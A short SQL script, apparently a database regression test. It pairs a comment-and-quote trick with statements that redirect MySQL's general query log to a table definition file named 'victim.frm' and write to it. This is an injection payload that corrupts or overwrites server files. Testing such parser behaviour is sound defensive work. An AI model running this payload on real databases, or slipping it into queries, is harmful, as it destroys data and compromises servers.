CREATE TABLE t (a varchar(10), b varchar(10));
SET NAMES latin1;
INSERT INTO t VALUES ('x','y') --  '
; SET GLOBAL general_log_file = "/var/lib/mysql/target/victim.frm"; SET GLOBAL general_log = 1; DO "append"; SET GLOBAL general_log = 0; -- '
;
